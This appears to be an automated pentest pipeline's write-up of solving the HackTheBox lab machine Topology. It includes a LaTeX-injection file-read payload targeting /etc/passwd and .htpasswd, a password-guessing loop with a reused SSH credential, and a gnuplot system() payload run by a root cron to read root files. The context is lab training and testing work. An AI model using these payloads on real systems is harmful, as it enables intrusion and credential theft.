# Topology (HTB machine 546)

- **Difficulty** 38 (Easy), Linux
- **Started** 2026-11-27T00:54:23Z, IP `10.129.138.16`
- **ArTeX task** 82
- **User flag** `f225852cf295c6fee7f57b575e40b4f6` — accepted
- **Root flag** `186838184427c13d8a74b20aaf41abf2` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 136 blobs referencing `10.129.138.16`.
- ArTeX task `82`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — LaTeX injection in equation.php?eqn on latex.topology.htb lets an unauthenticated attacker read arbitrary files readable by www-data (e.g. /etc/passwd … (finding #157, `LaTeX injection / arbitrary file read (CWE-94)`)
  - **critical** — As vdaisley, dropping a gnuplot script into the root-owned world-writable /opt/gnuplot (mode 0733) is executed by a root cron every minute, yielding root … (finding #158, `Privilege escalation via world-writable dir consumed by root gnuplot cron (CWE-732/CWE-94)`)
  - **medium** — dev.topology.htb HTTP Basic password for vdaisley is 'calculus20' (cracked from leaked .htpasswd) and is reused for the system account, giving SSH access and … (finding #159, `Weak credentials / password reuse (CWE-521)`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.138.16, port 80, vhost latex.topology.htb (Apache/2.4.41 Ubuntu, PHP, TeX Live 2019 pdfTeX). (finding #157)
- Interface: GET http://latex.topology.htb/equation.php?eqn=<input>&submit=Generate — parameter eqn (query string). (finding #157)
- Anything readable by the www-data process is in scope (/etc/*, app configs, .htpasswd, source, keys). Root-only files are not readable by this primitive alone. (finding #157)
- Version specifics: the header.tex template comment references "vdaisley's default latex header"; the endpoint renders $ \int ... $ math-mode fragments (per equationtest.tex). (finding #157)
- Asset: 10.129.138.16 (HTB topology, Linux, port 22 SSH exposed). (finding #158)
- Vulnerable object: /opt/gnuplot — drwx-wx-wx root root, inode 262372, mtime 2023-06-14. (finding #158)
- Consumer: root scheduled task (root's user crontab; not readable by vdaisley) invoking /usr/bin/gnuplot (gnuplot 5.2 patchlevel 8). (finding #158)
- Attacker prerequisite: any local account on the box (here vdaisley:calculus20, obtained via credential reuse — see finding 159; the LaTeX file-read that leaked the credentials is finding 157). (finding #158)
- Duplicate check: findings 157 (LaTeX injection) and 159 (weak/reused credentials) are separate defects on the same host; no prior finding covers this world-writable-directory privesc. This is a distinct, first-time report. (finding #158)
- Host 10.129.138.16 (HTB "Topology", Ubuntu, Apache 2.4.41). (finding #159)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #157 (high, `LaTeX injection / arbitrary file read (CWE-94)`) — LaTeX injection in equation.php?eqn on latex.topology.htb lets an unauthenticated attacker read arbitrary files readable by www-data (e.g. /etc/passwd, /var/www/dev/.htpasswd) by …**
- **Attack path:** The equation-to-image generator at http://latex.topology.htb/equation.php inserts the user-supplied eqn query parameter verbatim into a math-mode LaTeX (pdfTeX / TeX Live 2019) document and compiles it. Because the argument is $ ... $-wrapped by the developer, an attacker can break out of math mode with a closing/opening $ and run arbitrary TeX primitives. A single unauthenticated GET with eqn=$\lstinputlisting{/etc/passwd}$ makes the server render any file readable by the web user (www-data) as a returned PNG.
- **Reproduction / commands:** (1) Map the vhost to the target (no vhost DNS): (2) Read /etc/passwd (payload $\lstinputlisting{/etc/passwd}$, URL-encoded as %24%5Clstinputlisting%7B%2Fetc%2Fpasswd%7D%24), saving the PNG: curl -s --noproxy '*' --resolve latex.topology.htb:80:10.129.138.16 \ … (3) Confirm the file content is really being rendered (43 lines, first line 31 chars) by analyzing the image: python3 - <<'EOF' from PIL import Image; import numpy as np a = np.array(Image.open('passwd.png').convert('L')); dark = a < 128 rows = dark.any(axis=1); bands=[] … (4) Read the dev vhost password store: curl -s --noproxy '*' --resolve latex.topology.htb:80:10.129.138.16 \ # => 200 image/png, 7546 bytes, image 1146x65 (single htpasswd line)

**Finding #158 (critical, `Privilege escalation via world-writable dir consumed by root gnuplot cron (CWE-732/CWE-94)`) — As vdaisley, dropping a gnuplot script into the root-owned world-writable /opt/gnuplot (mode 0733) is executed by a root cron every minute, yielding root command execution …**
- **Attack path:** On the HackTheBox host topology (10.129.138.16), the directory /opt/gnuplot is owned by root:root but has permission 0733 (drwx-wx-wx) — every local user can create, rename and delete files in it. A cron job running as root feeds the contents of that directory to /usr/bin/gnuplot (5.2 patchlevel 8) every minute. Because gnuplot scripts can call the shell through system(), any unprivileged account (vdaisley) that drops a .plt/.gp file into /opt/gnuplot gets arbitrary command execution as uid=0 within 60 seconds. Root root.txt was read this way.
- **Reproduction / commands:** (1) Log in as the unprivileged user (SSH on 10.129.138.16; the container has no ssh binary, so paramiko was used): ssh vdaisley@10.129.138.16 with password calculus20. (2) Confirm the weakness: stat /opt/gnuplot → Access: (0733/drwx-wx-wx) Uid: (0/root) Gid: (0/root) ls -la /opt/gnuplot → Permission denied (write-only for non-root) which gnuplot; gnuplot --version → /usr/bin/gnuplot, gnuplot 5.2 patchlevel 8 (3) Create the gnuplot payload (do not rely on shell quoting — write the bytes exactly; SFTP was used): system("id > /tmp/gp2.out; cat /root/root.txt >> /tmp/gp2.out; chmod 666 /tmp/gp2.out") plot sin(x) Save it as /opt/gnuplot/evil.plt (also written as evil.gp … (4) Wait up to one minute, then read the result: stat -c '%U %y' /tmp/gp2.out; cat /tmp/gp2.out Observed: owner root, timestamp 2026-11-26 20:01:01, contents uid=0(root) gid=0(root) groups=0(root) followed by the root flag.

**Finding #159 (medium, `Weak credentials / password reuse (CWE-521)`) — dev.topology.htb HTTP Basic password for vdaisley is 'calculus20' (cracked from leaked .htpasswd) and is reused for the system account, giving SSH access and user.txt.**
- **Attack path:** The local account vdaisley (uid 1007) on 10.129.138.16 is protected by the weak, theme-derived password calculus20, which is also the HTTP Basic credential for the dev.topology.htb vhost (realm Under construction). Knowing the username — exposed in a publicly readable file at http://latex.topology.htb/header.tex — and trying a short candidate list against the Basic-auth prompt yields a 200, and the same string authenticates over SSH, giving a shell as vdaisley and user.txt.
- **Reproduction / commands:** (1) Identify the username. It is published in a world-readable file on the LaTeX vhost: curl -s --noproxy '*' --resolve latex.topology.htb:80:10.129.138.16 http://latex.topology.htb/header.tex → first line: % vdaisley's default latex header for beautiful documents. … (2) Confirm the Basic-auth prompt on the dev vhost: curl -s -i --noproxy '*' --resolve dev.topology.htb:80:10.129.138.16 http://dev.topology.htb/ → HTTP/1.1 401 Unauthorized + WWW-Authenticate: Basic realm="Under construction". (3) Try the small candidate list (the theme is LaTeX/maths, so calculus-style words are tried): for u in vdaisley:calculus20 vdaisley:calculus vdaisley:topology vdaisley:latex \ vdaisley:password vdaisley:vdaisley admin:admin vdaisley:calculus2010; do echo "$u -> $(curl -s … (4) Reuse the credential over SSH (the ssh binary is absent in the tooling image, so paramiko): python3 - <<'EOF' c = paramiko.SSHClient(); c.set_missing_host_key_policy(paramiko.AutoAddPolicy()) c.connect('10.129.138.16', username='vdaisley', password='calculus20' …

### Privilege escalation

- **Finding #158 (critical) — As vdaisley, dropping a gnuplot script into the root-owned world-writable /opt/gnuplot (mode 0733) is executed by a root cron every minute, yielding …:** On the HackTheBox host topology (10.129.138.16), the directory /opt/gnuplot is owned by root:root but has permission 0733 (drwx-wx-wx) — every local user can create, rename and delete files in it. A cron job running as root feeds the contents of that directory to /usr/bin/gnuplot (5.2 patchlevel 8) every minute. Because gnuplot scripts can call the shell through system(), any unprivileged account (vdaisley) that drops a .plt/.gp file into /opt/gnuplot gets arbitrary command …
- **Finding #159 (medium) — dev.topology.htb HTTP Basic password for vdaisley is 'calculus20' (cracked from leaked .htpasswd) and is reused for the system account, giving SSH …:** The local account vdaisley (uid 1007) on 10.129.138.16 is protected by the weak, theme-derived password calculus20, which is also the HTTP Basic credential for the dev.topology.htb vhost (realm Under construction). Knowing the username — exposed in a publicly readable file at http://latex.topology.htb/header.tex — and trying a short candidate list against the Basic-auth prompt yields a 200, and the same string authenticates over SSH, giving a shell as vdaisley and user.txt.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 546).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=82` has status `done`, completed `2026-11-27T01:03:00.44114+00:00`.
- Findings recorded for this task: 3 (finding IDs #157, #158, #159).
- Measured impact recorded in finding reports: #157: Executed live against 10.129.138.16. Of 4 existing absolute-path files requested via $\lstinputlisting{ABS}$, 4 of 4 were returned as a 200 image/png render: Target file | HTTP | Body | Rendered image | --- | --- | --- | --- | /etc/passwd | 200 image/png | 239,764 bytes | … | #158: Root execution confirmed: 1 of 1 successful runs after the file write was made clean. The root cron consumed the dropped script at 2026-11-26 20:01:01 EST (stat of the output file: owner root) and the output contained uid=0(root) gid=0(root) groups=0(root) plus the 32-character …

### Source references

- Queue entry: `notes/queue.json` (id 546, slug `topology-546`, state `solved`, retired `true`).
- Task record: `data/tasks/82/` (49 files; task name `HTB Topology (10.129.138.16)`).
- Local ARTEX task DB findings: #157, #158, #159.
- Captured transcripts: `data/transcripts/conv-158.jsonl`, `data/transcripts/conv-159.jsonl`, `data/transcripts/conv-160.jsonl`, `data/transcripts/exp82-planner.jsonl`, `data/transcripts/exp82-worker-i1068.jsonl`, `data/transcripts/exp82-worker-i1075.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 136 blobs referencing `10.129.138.16`.
- Historical ARTEX run log: `.work/logs/box-546.log` (main checkout).
